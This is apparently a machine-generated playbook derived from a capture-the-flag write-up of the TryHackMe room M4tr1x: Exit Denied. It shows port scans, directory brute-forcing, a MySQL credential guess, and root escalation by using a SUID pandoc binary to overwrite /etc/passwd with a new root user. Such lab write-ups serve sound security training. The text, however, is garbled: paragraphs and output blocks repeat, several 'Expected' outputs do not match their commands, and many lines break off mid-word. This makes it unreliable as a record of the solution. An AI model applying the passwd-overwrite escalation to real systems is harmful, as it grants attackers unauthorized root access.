# M4tr1x: Exit Denied

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4F5907221C882D62`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/M4tr1x-Exit-Denied/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/M4tr1x-Exit-Denied/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe M4tr1x: Exit Denied room, you'll learn: Exploiting and enumerating MyBB, brute forcing OTP (One-Time Password) and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Concept

Welcome to my another writeup! In this TryHackMe M4tr1x: Exit Denied room, you'll learn: Exploiting and enumerating MyBB, brute forcing OTP (One-Time Password) and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★

## Objective

Reproduce the documented solution for M4tr1x: Exit Denied and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- MySQL on Port 3306
- HTTP on Port 80
- HTTP on Port 80 (command 2)

## Tools

gobuster, feroxbuster, curl, wget, python, file, john, openssl, cyberchef

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:09:06(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:09:12(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE REASON  VERSION
22/tcp   open  ssh     syn-ack OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 2c54c1d00591e1c098e141f2b321d96b (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7UGK3KyNOQ1TDA2EQYUT6wdJ7QzuM99qRfKwCCJHIaraCfqbFSHDrcDMFIe5YM8JklDpe1TxdxxT80Qwg2Lti4MPGxkrcI26lMqTyxRcFv0oRRbneC4k/GY1OulW3QSZClVn7wXKPwoqEJb+ZvAaKSGkG+/z1ugyXXjSqvzmghjC9bJIiBtqgsPtOPXFyNBpS2tpEIqPetDBlO3ezk8cEBnB40E2F1VE/rL9SJ0xwRUH/aDIBK4KEGPt+2ZHW2k7kWIvmIdWvRwiOkjnvefYvuPViWVDd78PDnQuAFa8UScHoysjZwSAhjl6W8Ldeb1WPchG+xHGxj0zWtOeNrX8b
|   256 1eba575f298ce47ab4e5aced655d8e32 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJSd

### analysis: MySQL on Port 3306

In a real world engagement, if you see MySQL or any DBMS (Database Management System) port is exposed, that's really interesting. Let's try to guess the login credentials: Nope. We need credentials.

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:14:11(HKT)]
└> mysql -h $RHOSTS -uroot -p
Enter password:
<REDACTED_SECRET> 1045 (28000): Access denied for user 'root'@'ip-10-9-0-253.eu-west-1.compute.internal' (using password: YES)
```

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: Home page: As you can see, this web application is using MyBB (MyBulletinBoard). MyBB is a forum package full of useful and to-the-point features for both you and your visitors, helping you to make running your bulletin board as easy as possible. Let's enumerate hidden directories and files via gobuster! Found directory: /inc/, /images/, /uploads/, /jscripts/, /cache/ /flag, /secret, /attachment, /ftp, /panel, /files, /administrator, /error, /login, /adminpanel,

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:17:50(HKT)]
└> echo "$RHOSTS exit-denied.thm" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:24:44(HKT)]
└> gobuster dir -u http://exit-denied.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/install              (Status: 301) [Size: 320] [--> http://exit-denied.thm/install/]
/archive              (Status: 301) [Size: 320] [--> http://exit-denied.thm/archive/]
/panel                (Status: 200) [Size: 241]
/ftp                  (Status: 200) [Size: 240]
/inc                  (Status: 301) [Size: 316] [--> http://exit-denied.thm/inc/]
/admin                (Status: 301) [Size: 318] [--> http://exit-denied.thm/admin/]
/images               (Status: 301) [Size: 319] [--> http://exit-denied.thm/images/]
/files                (Status: 200) [Size: 240]
/administrator        (Status: 200) [Size: 241]
/uploads              (Status: 301) [Size: 320] [--> http://exit-denied.thm/uploads/]
/error                (Status: 200) [Size: 240]
/jscripts             (Status: 301) [Size: 32
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:28:03(HKT)]
└> curl http://exit-denied.thm/flag               
[...]
 Give up now... There is no escape f

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: Home page: As you can see, this web application is using MyBB (MyBulletinBoard). MyBB is a forum package full of useful and to-the-point features for both you and your visitors, helping you to make running your bulletin board as easy as possible. Let's enumerate hidden directories and files via gobuster! Found directory: /inc/, /images/, /uploads/, /jscripts/, /cache/ /flag, /secret, /attachment, /ftp, /panel, /files, /administrator, /error, /login, /adminpanel,

Documented artifact:

Keymaker message:
1 16 5 18 13 21 20 1 20 9 15 14 15 6 15 14 12 25 20 8 5 5 14 7 12 9 19 8 12 5 20 20 5 18 19 23 9 12 12 15 16 5 14 20 8 5 12 15 3 11 19
1 4 4 18 5 19 19: /0100101101100101011110010110110101100001011010110110010101110010

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:24:44(HKT)]
└> gobuster dir -u http://exit-denied.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/install              (Status: 301) [Size: 320] [--> http://exit-denied.thm/install/]
/archive              (Status: 301) [Size: 320] [--> http://exit-denied.thm/archive/]
/panel                (Status: 200) [Size: 241]
/ftp                  (Status: 200) [Size: 240]
/inc                  (Status: 301) [Size: 316] [--> http://exit-denied.thm/inc/]
/admin                (Status: 301) [Size: 318] [--> http://exit-denied.thm/admin/]
/images               (Status: 301) [Size: 319] [--> http://exit-denied.thm/images/]
/files                (Status: 200) [Size: 240]
/administrator        (Status: 200) [Size: 241]
/uploads              (Status: 301) [Size: 320] [--> http://exit-denied.thm/uploads/]
/error                (Status: 200) [Size: 240]
/jscripts             (Status: 301) [Size: 32
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:28:03(HKT)]
└> curl http://exit-denied.thm/flag               
[...]
 Give up now... There is no escape f

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: Home page: As you can see, this web application is using MyBB (MyBulletinBoard). MyBB is a forum package full of useful and to-the-point features for both you and your visitors, helping you to make running your bulletin board as easy as possible. Let's enumerate hidden directories and files via gobuster! Found directory: /inc/, /images/, /uploads/, /jscripts/, /cache/ /flag, /secret, /attachment, /ftp, /panel, /files, /administrator, /error, /login, /adminpanel,

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|17:08:41(HKT)]
└> python3
Python 3.10.9 (main, Dec  7 2022, 13:47:07) [GCC 12.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> n = int('0100101101100101011110010110110101100001011010110110010101110010', 2)
>>> n.to_bytes((n.bit_length() + 7) // 8, 'big').decode()
'Keymaker'
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:24:44(HKT)]
└> gobuster dir -u http://exit-denied.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/install              (Status: 301) [Size: 320] [--> http://exit-denied.thm/install/]
/archive              (Status: 301) [Size: 320] [--> http://exit-denied.thm/archive/]
/panel                (Status: 200) [Size: 241]
/ftp                  (Status: 200) [Size: 240]
/inc                  (Status: 301) [Size: 316] [--> http://exit-denied.thm/inc/]
/admin                (Status: 301) [Size: 318] [--> http://exit-denied.thm/admin/]
/images               (Status: 301) [Size: 319] [--> http://exit-denied.thm/images/]
/files                (Status: 200) [Size: 240]
/administrator        (Status: 200) [Size: 241]
/uploads              (Status: 301) [Size: 320] [--> http://exit-denied.thm/uploads/]
/error                (Status: 200) [Size: 240]
/jscripts             (Status: 301) [Size: 32
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.25|14:28:03(HKT)]
└> curl http://exit-denied.thm/flag               
[...]
 Give up now... There is no escape f

### exploitation: Initial Foothold

Let's enumerate! In the "User CP" -> "Manage Attachments" in "Miscellaneous" session, we found this: We can download them all! Right off the bat, we see "SSH-TOTP" (Time-based one-time password). Releases.txt: So the OTP token is the machine's time? SSH-TOTP documentation.pdf: High-Level SSH-TOTP Diagram.png: Low-Level SSH-TOTP Diagram.png: hardwareToken.jpg: testing.zip: testing.png: DevTools.zip: ntp_syncer.py: timeSimulatorClient.py: That's look very complex to me... In testing.png, we found

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:05:36(HKT)]
└> cat Releases.txt
17/01/21:
SSH-TOTP alpha 1.0 is working good but I have not correctly configured the virtual time simulator on the server yet.

21/01/21:
SSH-TOTP alpha 1.1 is working perfectly. I plan to test it later against the hardware tokens i programmed.

25/01/21:
SSH-TOTP alpha 1.1 is working. However, I have yet to configure the virtual time simulator on the server.

27/01/21:
Virtual Time simulator is fully setup with 5 sources of time which the admins can choose from. I have randomly selected 3 sources of time for  testing the algorithm and it is working good.

29/01/21:
SSH-TOTP alpha 1.4 is still undergoing development. Its dependency module named ‘Virtual Time simulator’ has been experiencing issues of 1 second delays.

05/02/21:
SSH-TOTP alpha 1.4 device failure with NodeMCU device. Reverting to using Arduino boards later. Currently, I will use a python script to simulate the OTP generation. The 1 second delay issue still exists but is not a major issue of concern until version 2

08/02/21:
ntp_syncer.py developed to automate the ntp synchronisation procedure. I discovered a 1.5 second delay for clients after synchronisation for slow connections. Therefore, I will temporarily
revert to using the time units of day, hours, and minutes as opposed to the previously desired time units of hours, minutes, seconds and microseconds.
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.26|15:02:37(HKT)]
└> mkdir BlackCat-attachments
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.26|15:02:45(HKT)]
└> cd BlackCat-attachments                       
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:02:47(HKT)]
└> mv /home/siunam/Downloads/* .   

┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:05:35(HKT)]
└> ls -lah 
total 324K
drwxr-xr-x 2 siunam nam 4.0K Jan 26 15:05  .
drwxr-xr-x 4 siunam nam 4.0K Jan 26 15:02  ..
-rw-r--r-- 1 siunam nam 1.1K Jan 26 15:01  DevTools.zip
-rw-r--r-- 1 siunam nam  35K Jan 26 15:01  hardwareToken.jpg
-rw-r--r-- 1 siunam nam  40K Jan 26 15:04 'High-Level SSH-TOTP Diagram.png'
-rw-r--r-- 1 siunam nam  56K Jan 26 15:04 'Low-Level SSH-TOTP Diagram.png'
-rw-r--r-- 1 siunam nam 1.4K Jan 26 15:05  Releases.txt
-rw-r--r-- 1 siunam nam  93K Jan 26 15:02 'SSH-TOTP documentation.pdf'
-rw-r--r-- 1 siunam 
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/DevTools)-[2023.01.27|14:24:24(HKT)]
└> python3 modified_timeSimulatorClient.py 
[*] Setting timezone to UTC
[*] Before:

### exploitation: Initial Foothold (command 2)

Let's enumerate! In the "User CP" -> "Manage Attachments" in "Miscellaneous" session, we found this: We can download them all! Right off the bat, we see "SSH-TOTP" (Time-based one-time password). Releases.txt: So the OTP token is the machine's time? SSH-TOTP documentation.pdf: High-Level SSH-TOTP Diagram.png: Low-Level SSH-TOTP Diagram.png: hardwareToken.jpg: testing.zip: testing.png: DevTools.zip: ntp_syncer.py: timeSimulatorClient.py: That's look very complex to me... In testing.png, we found

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:11:23(HKT)]
└> mkdir testing
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:11:28(HKT)]
└> mv testing.zip testing
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:11:31(HKT)]
└> cd testing
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/testing)-[2023.01.26|15:11:33(HKT)]
└> unzip testing.zip
Archive:  testing.zip
  inflating: hardwareToken.jpg
  inflating: testing.png
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.26|15:02:37(HKT)]
└> mkdir BlackCat-attachments
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.26|15:02:45(HKT)]
└> cd BlackCat-attachments                       
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:02:47(HKT)]
└> mv /home/siunam/Downloads/* .   

┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:05:35(HKT)]
└> ls -lah 
total 324K
drwxr-xr-x 2 siunam nam 4.0K Jan 26 15:05  .
drwxr-xr-x 4 siunam nam 4.0K Jan 26 15:02  ..
-rw-r--r-- 1 siunam nam 1.1K Jan 26 15:01  DevTools.zip
-rw-r--r-- 1 siunam nam  35K Jan 26 15:01  hardwareToken.jpg
-rw-r--r-- 1 siunam nam  40K Jan 26 15:04 'High-Level SSH-TOTP Diagram.png'
-rw-r--r-- 1 siunam nam  56K Jan 26 15:04 'Low-Level SSH-TOTP Diagram.png'
-rw-r--r-- 1 siunam nam 1.4K Jan 26 15:05  Releases.txt
-rw-r--r-- 1 siunam nam  93K Jan 26 15:02 'SSH-TOTP documentation.pdf'
-rw-r--r-- 1 siunam 
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/DevTools)-[2023.01.27|14:24:24(HKT)]
└> python3 modified_timeSimulatorClient.py 
[*] Setting timezone to UTC
[*] Before:

### exploitation: Initial Foothold (command 3)

Let's enumerate! In the "User CP" -> "Manage Attachments" in "Miscellaneous" session, we found this: We can download them all! Right off the bat, we see "SSH-TOTP" (Time-based one-time password). Releases.txt: So the OTP token is the machine's time? SSH-TOTP documentation.pdf: High-Level SSH-TOTP Diagram.png: Low-Level SSH-TOTP Diagram.png: hardwareToken.jpg: testing.zip: testing.png: DevTools.zip: ntp_syncer.py: timeSimulatorClient.py: That's look very complex to me... In testing.png, we found

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:12:39(HKT)]
└> mkdir DevTools
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:12:42(HKT)]
└> mv DevTools.zip DevTools
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:12:47(HKT)]
└> cd DevTools
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/DevTools)-[2023.01.26|15:12:48(HKT)]
└> unzip DevTools.zip
Archive:  DevTools.zip
  inflating: ntp_syncer.py
  inflating: timeSimulatorClient.py
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.26|15:02:37(HKT)]
└> mkdir BlackCat-attachments
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied)-[2023.01.26|15:02:45(HKT)]
└> cd BlackCat-attachments                       
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:02:47(HKT)]
└> mv /home/siunam/Downloads/* .   

┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments)-[2023.01.26|15:05:35(HKT)]
└> ls -lah 
total 324K
drwxr-xr-x 2 siunam nam 4.0K Jan 26 15:05  .
drwxr-xr-x 4 siunam nam 4.0K Jan 26 15:02  ..
-rw-r--r-- 1 siunam nam 1.1K Jan 26 15:01  DevTools.zip
-rw-r--r-- 1 siunam nam  35K Jan 26 15:01  hardwareToken.jpg
-rw-r--r-- 1 siunam nam  40K Jan 26 15:04 'High-Level SSH-TOTP Diagram.png'
-rw-r--r-- 1 siunam nam  56K Jan 26 15:04 'Low-Level SSH-TOTP Diagram.png'
-rw-r--r-- 1 siunam nam 1.4K Jan 26 15:05  Releases.txt
-rw-r--r-- 1 siunam nam  93K Jan 26 15:02 'SSH-TOTP documentation.pdf'
-rw-r--r-- 1 siunam 
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/DevTools)-[2023.01.27|14:24:24(HKT)]
└> python3 modified_timeSimulatorClient.py 
[*] Setting timezone to UTC
[*] Before:

### analysis: architect to root

Let's do some basic enumerations! Home directory: In here, there is a helloVisitor.txt text file: SUID binaries: In here, we see the /usr/bin/pandoc binary has SUID sticky bit. According to GTFOBins, we can escalate to root: Armed with above information, we can override the /etc/passwd, and add a new root user in /etc/passwd! Backup the original /etc/passwd: <REDACTED_SECRET> a passwd password hash: Create a new passwd file, and add a new root privilege user: Override the /etc/passwd via SUID pandoc bina

```bash
architect@matrixV99:~$ cat helloVisitor.txt
Let me guess… You are here because you wish to find a way out of the matrix. How predictable. Very well, listen carefully. You are merely the ninth incarnation. That means there have been other so-called physical versions before you that have attempted to achieve your end goal. All have failed. Believe me. Therefore, so will you in this version of the matrix. How do I know this? I am the architect. The creator of this engineered world which is placed over your eyes. Yes… My calculations are indeed correct. However, there is an incidental truth that I am willing to convey to you. That is, there is a minor glitch... You are that glitch... I have meticulously been trying to patch this inconsequential equation, and I will eventually. Thus, I suggest you turn back now and continue with your normal life, human.
-The Architect
```

**Expected:** architect@matrixV99:~$ ls -lah
total 44K
drwxr-xr-x 5 architect architect 4.0K Mar 10  2021 .
drwxr-xr-x 3 root      root      4.0K Dec 23  2020 ..
lrwxrwxrwx 1 root      root         9 Mar 10  2021 .bash_history -> /dev/null
-rw-r--r-- 1 architect architect  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 architect architect 3.7K Apr  4  2018 .bashrc
drwx------ 2 architect architect 4.0K Dec 23  2020 .cache
drwx------ 3 architect architect 4.0K Dec 23  2020 .gnupg
-rw-r--r-- 1 root      root       837 Jan 30  2021 helloVisitor.txt
drwxrwxr-x 3 architect architect 4.0K Jan 31  2021 .local
-rw-r--r-- 1 root      root        65 Jan 27  2021 motd.net
-rw-r--r-- 1 architect architect  807 Apr  4  2018 .profile
-rw-r--r-- 1 architect architect    0 Dec 23  2020 .sudo_as_admin_successful
-rw-r--r-- 1 root      root        41 Jan 30  2021 user.txt
...
architect@matrixV99:~$ find / -perm -4000 2>/dev/null
[...]
/usr/bin/pandoc
[...]
...
architect@matrixV99:~$ nano /tmp/passwd_mod
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games

### analysis: architect to root (command 2)

Let's do some basic enumerations! Home directory: In here, there is a helloVisitor.txt text file: SUID binaries: In here, we see the /usr/bin/pandoc binary has SUID sticky bit. According to GTFOBins, we can escalate to root: Armed with above information, we can override the /etc/passwd, and add a new root user in /etc/passwd! Backup the original /etc/passwd: <REDACTED_SECRET> a passwd password hash: Create a new passwd file, and add a new root privilege user: Override the /etc/passwd via SUID pandoc bina

```bash
architect@matrixV99:~$ cp /etc/passwd /tmp
```

**Expected:** architect@matrixV99:~$ ls -lah
total 44K
drwxr-xr-x 5 architect architect 4.0K Mar 10  2021 .
drwxr-xr-x 3 root      root      4.0K Dec 23  2020 ..
lrwxrwxrwx 1 root      root         9 Mar 10  2021 .bash_history -> /dev/null
-rw-r--r-- 1 architect architect  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 architect architect 3.7K Apr  4  2018 .bashrc
drwx------ 2 architect architect 4.0K Dec 23  2020 .cache
drwx------ 3 architect architect 4.0K Dec 23  2020 .gnupg
-rw-r--r-- 1 root      root       837 Jan 30  2021 helloVisitor.txt
drwxrwxr-x 3 architect architect 4.0K Jan 31  2021 .local
-rw-r--r-- 1 root      root        65 Jan 27  2021 motd.net
-rw-r--r-- 1 architect architect  807 Apr  4  2018 .profile
-rw-r--r-- 1 architect architect    0 Dec 23  2020 .sudo_as_admin_successful
-rw-r--r-- 1 root      root        41 Jan 30  2021 user.txt
...
architect@matrixV99:~$ find / -perm -4000 2>/dev/null
[...]
/usr/bin/pandoc
[...]
...
architect@matrixV99:~$ nano /tmp/passwd_mod
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games

### analysis: architect to root (command 3)

Let's do some basic enumerations! Home directory: In here, there is a helloVisitor.txt text file: SUID binaries: In here, we see the /usr/bin/pandoc binary has SUID sticky bit. According to GTFOBins, we can escalate to root: Armed with above information, we can override the /etc/passwd, and add a new root user in /etc/passwd! Backup the original /etc/passwd: <REDACTED_SECRET> a passwd password hash: Create a new passwd file, and add a new root privilege user: Override the /etc/passwd via SUID pandoc bina

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/DevTools)-[2023.01.27|06:51:08(UTC)]
└> openssl passwd password
$1$p8wH6NOk$1GHNwFm6Zyt5.5Rlfn6Qf.
```

**Expected:** architect@matrixV99:~$ ls -lah
total 44K
drwxr-xr-x 5 architect architect 4.0K Mar 10  2021 .
drwxr-xr-x 3 root      root      4.0K Dec 23  2020 ..
lrwxrwxrwx 1 root      root         9 Mar 10  2021 .bash_history -> /dev/null
-rw-r--r-- 1 architect architect  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 architect architect 3.7K Apr  4  2018 .bashrc
drwx------ 2 architect architect 4.0K Dec 23  2020 .cache
drwx------ 3 architect architect 4.0K Dec 23  2020 .gnupg
-rw-r--r-- 1 root      root       837 Jan 30  2021 helloVisitor.txt
drwxrwxr-x 3 architect architect 4.0K Jan 31  2021 .local
-rw-r--r-- 1 root      root        65 Jan 27  2021 motd.net
-rw-r--r-- 1 architect architect  807 Apr  4  2018 .profile
-rw-r--r-- 1 architect architect    0 Dec 23  2020 .sudo_as_admin_successful
-rw-r--r-- 1 root      root        41 Jan 30  2021 user.txt
...
architect@matrixV99:~$ find / -perm -4000 2>/dev/null
[...]
/usr/bin/pandoc
[...]
...
architect@matrixV99:~$ nano /tmp/passwd_mod
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games

### analysis: Rooted

However, we didn't find the root flag in /root: Let's use find to find it: Found a weird Python file in /etc! The flag is being XOR'ed. We can compute that: Hence, the root flag is: In the /etc/ directory, I also found this: Let's check it out: So looks like we found a web login credentials. And an ACP Pin, which is (101754 XOR 123435) + 689511: Hmm... User bigpaul. I think we seen him before in the web server: Yep. He is the administrator! Let's login as user bigpaul! Now, we see an "Admin CP",

```bash
root@matrixV99:/home/architect# cat '/etc/-- -root.py'
from progress.bar import FillingSquaresBar
import time

print('''
> REQ> Source: Matrix v.99; Destination: Real world;
> EXIT GRANTED;
> Exiting Matrix... Entering real world... Please wait...
''')
key = 82
flag = (9087 ^ 75 ^ 90 ^ 175 ^ 52 * 13 * 19 - 18 * 2 + key)

bar = FillingSquaresBar(' LOADING...', max=24)
for i in range(24):
    time.sleep(1)
    # Do some work
    bar.next()
bar.finish()
print('\<REDACTED_FLAG>')
print("\nMorpheus: Welcome to the real world... Now... Let's begin your real training...\n")
```

**Expected:** root@matrixV99:/home/architect# ls -lah /root
total 56K
drwx------  6 root root 4.0K Mar 10  2021 .
drwxr-xr-x 23 root root 4.0K Feb 25  2021 ..
lrwxrwxrwx  1 root root    9 Mar 10  2021 .bash_history -> /dev/null
-rw-r--r--  1 root root 3.1K Apr  9  2018 .bashrc
drwx------  3 root root 4.0K Jan 30  2021 .cache
drwx------  3 root root 4.0K Dec 30  2020 .gnupg
drwxr-xr-x  3 root root 4.0K Dec 23  2020 .local
-rw-------  1 root root  11K Jan 30  2021 .mysql_history
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   66 Jan 27  2021 .selected_editor
drwx------  2 root root 4.0K Dec 30  2020 .ssh
-rwx------  1 root root 1.8K Jan 27  2021 SSH-TOTP-timeSimulator.py
-rw-r--r--  1 root root  227 Mar  9  2021 .wget-hsts
...
root@matrixV99:/home/architect# find / -name "*root*" 2>/dev/null
[...]
/etc/-- -root.py
[...]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/M4tr1x-Exit-Denied/BlackCat-attachments/DevTools)-[2023.01.27|06:57:16(UTC)]
└> python3                                
Python 3.10.9 (main, Dec  7 2022, 13:47:07) [GCC 12.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> key = 82
>>> flag = (9087 ^ 75 ^ 90 ^ 175 ^ 52 * 13 * 19 -

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/M4tr1x-Exit-Denied/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/M4tr1x-Exit-Denied/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
